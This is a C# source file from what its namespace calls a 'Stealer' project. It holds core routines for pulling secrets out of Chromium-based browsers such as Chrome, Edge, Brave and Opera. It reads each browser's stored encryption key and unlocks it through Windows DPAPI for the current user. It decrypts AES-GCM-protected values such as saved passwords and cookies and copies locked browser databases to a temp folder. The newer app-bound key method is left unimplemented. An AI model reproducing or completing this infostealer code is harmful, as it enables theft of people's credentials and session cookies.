using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;

namespace WallSight.Stealer.Core.Browsers;

public static class BrowserGrabberCore
{
    public static string? ReadEncryptedKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            using JsonDocument doc = JsonDocument.Parse(json);
            JsonElement root = doc.RootElement;
            if (!root.TryGetProperty("os_crypt", out JsonElement osCrypt))
                return null;
            if (osCrypt.TryGetProperty("app_bound_encrypted_key", out JsonElement appBound))
                return appBound.GetString();
            if (osCrypt.TryGetProperty("encrypted_key", out JsonElement encKey))
                return encKey.GetString();
            return null;
        }
        catch (System.Exception)
        {
            return null;
        }
    }

    public static byte[]? DecryptMasterKeyV10(byte[] encryptedKey)
    {
        try
        {
            int dpapiPrefixLen = 5;
            byte[] keyBlob = new byte[encryptedKey.Length - dpapiPrefixLen];
            Array.Copy(encryptedKey, dpapiPrefixLen, keyBlob, 0, keyBlob.Length);
            return ProtectedData.Unprotect(keyBlob, null, DataProtectionScope.CurrentUser);
        }
        catch (System.Exception)
        {
            return null;
        }
    }

    public static byte[]? GetMasterKeyV20(string exePath, string profilePath)
    {
        // TODO: реализовать получение ключа через app-bound encryption (v20)
        throw new NotImplementedException("v20 master key extraction is not implemented.");
    }

    public static string FindBrowserExePath(string browserName)
    {
        var exeMap = new Dictionary<string, string>
        {
            { "Chrome", "chrome.exe" },
            { "Edge", "msedge.exe" },
            { "Brave", "brave.exe" },
            { "Opera", "opera.exe" },
            { "OperaGX", "opera.exe" },
            { "Vivaldi", "vivaldi.exe" },
            { "Chromium", "chrome.exe" },
            { "ComodoDragon", "dragon.exe" },
            { "CocCoc", "coccoc.exe" },
            { "360Browser", "360browser.exe" },
        };
        if (!exeMap.TryGetValue(browserName, out string? exeName))
            throw new NotImplementedException(
                $"[FindBrowserExePath ERROR]: {browserName} not implemented in exeMap list"
            );

        string keyPath = $@"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{exeName}";
        using var key =
            Registry.LocalMachine.OpenSubKey(keyPath)
            ?? throw new KeyNotFoundException(
                $"[FindBrowserExePath ERROR]: Key '{keyPath}' doesn't exist in current registry"
            );

        return key.GetValue("")?.ToString() ?? string.Empty;
    }

    public static string DecryptValue(byte[] encrypted, byte[] key)
    {
        if (encrypted == null || encrypted.Length < 28)
            throw new InvalidDataException(
                "[DecryptValue ERROR] Encrypted data equal null, or smaller than 28 bytes"
            );

        int offset = 0;
        if (
            encrypted[0] == 0x76 // V
            && encrypted[1] == 0x31 // 1
            && (
                encrypted[2] == 0x30 // 0
                || encrypted[2] == 0x31 // 1
            )
        )
            offset = 3;

        int nonceLen = 12;
        int authTagLen = 16;

        if (encrypted.Length <= offset + nonceLen + authTagLen)
            throw new InvalidDataException(
                "[DecryptValue ERROR] Have no cipher text in encrypted value"
            );

        byte[] nonce = new byte[nonceLen];
        Array.Copy(encrypted, offset, nonce, 0, nonceLen);
        byte[] authTag = new byte[authTagLen];
        Array.Copy(encrypted, encrypted.Length - authTagLen, authTag, 0, authTagLen);

        int cipherLen = encrypted.Length - offset - nonceLen - authTagLen;
        byte[] cipher = new byte[cipherLen];
        Array.Copy(encrypted, offset + nonceLen, cipher, 0, cipherLen);

        byte[] plain = new byte[cipherLen];

        using var aes = new AesGcm(key, authTagLen);
        aes.Decrypt(nonce, cipher, authTag, plain);
        return Encoding.UTF8.GetString(plain);
    }

    public static string CopyDatabaseToTemp(string dbPath, string suffix = "")
    {
        string tempDb = Path.Combine(Path.GetTempPath(), $"{Guid.NewGuid():N}_{suffix}");
        using var src = File.Open(
            dbPath,
            FileMode.Open,
            FileAccess.Read,
            FileShare.ReadWrite | FileShare.Delete
        );
        using var dst = File.Create(tempDb);
        src.CopyTo(dst);
        return tempDb;
    }

    public static int IndexOf(byte[] source, byte[] pattern)
    {
        if (pattern.Length == 0)
            return 0;
        int max = source.Length - pattern.Length;
        for (int i = 0; i <= max; i++)
        {
            bool found = true;
            for (int j = 0; j < pattern.Length; j++)
            {
                if (source[i + j] != pattern[j])
                {
                    found = false;
                    break;
                }
            }
            if (found)
                return i;
        }
        return -1;
    }

    public static byte[] ComputeSha1Hash(byte[] data)
    {
        using var sha1 = SHA1.Create();
        return sha1.ComputeHash(data);
    }
}
